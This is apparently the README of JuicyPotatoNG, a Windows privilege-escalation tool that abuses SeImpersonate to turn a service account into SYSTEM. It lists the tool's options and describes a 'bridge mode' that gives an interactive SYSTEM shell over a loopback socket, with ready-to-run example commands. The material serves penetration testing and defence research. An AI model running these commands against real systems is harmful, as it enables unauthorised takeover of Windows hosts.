# JuicyPotatoNG

Just another Windows Local Privilege Escalation from Service Account to System. Full details at --> https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/ 

## Usage

```
         JuicyPotatoNG v2
         by decoder_it & splinter_code


Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch


Optional args:
-l <port>: COM server listen port (Default 10247)
-a <argument>: command line argument to pass to program (default NULL)
-c <CLSID>: (Default {854A20FB-2D44-457D-992F-EF13785D2B51})
-i : interactive console (valid only with CreateProcessAsUser, i.e. -t u)

Bridge mode (interactive SYSTEM shell over loopback):
-w : enable the loopback bridge (program defaults to cmd.exe; -p overrides)
-P <port>, --port <port> : bridge listener port (Default 4444)
    With -w, -t defaults to * (CreateProcessWithTokenW first) and -p
    defaults to cmd.exe. Loopback only (127.0.0.1).
    --bridge is internal, used by the child; do not pass it manually.


Additional modes:
-b : Bruteforce all CLSIDs. !ALERT: USE ONLY FOR TESTING. About 1000 processes will be spawned!
-s : Seek for a suitable COM port not filtered by the Windows firewall
```

## Bridge mode

After the potato trigger steals a SYSTEM token, the normal launch paths put the
target process on a desktop that may not be visible (session 0 / non-interactive
service context), and `CreateProcessAsUser` additionally requires
`SeAssignPrimaryToken`. Bridge mode gives you an interactive SYSTEM shell in the
console you already have instead:

1. `JuicyPotatoNG -w` binds `127.0.0.1:<port>` (default `4444`) and starts a
   relay thread.
2. It launches this same binary as SYSTEM:
   ```
   "<self>" --bridge <port> "<program>" "<args>"
   ```
3. The child connects back, runs `<program>` with pipe-backed standard handles
   and relays bytes between the pipes and the socket.
4. The relay thread bridges your console to the socket, so you interact with the
   shell directly in the same window.

```
your console <-> listener socket <-> bridge child <-> pipes <-> program
```

This path is loopback-only, needs no desktop access, and works with either
`-t t` (only needs `SeImpersonate`) or `-t u`.

Examples:

```
JuicyPotatoNG -w                     rem SYSTEM cmd.exe shell on 127.0.0.1:4444
JuicyPotatoNG -w -P 5555             rem same, on port 5555
JuicyPotatoNG -w -p powershell.exe   rem run PowerShell as SYSTEM instead
JuicyPotatoNG -w -t u -p cmd.exe     rem force the CreateProcessAsUser path

JuicyPotatoNG -t u -p cmd.exe -i     rem interactive console on the desktop (no bridge)
```

## Demo

![demo](demo.png)

## Authors

* [Andrea Pierini](https://twitter.com/decoder_it)
* [Antonio Cocomazzi](https://twitter.com/splinter_code)
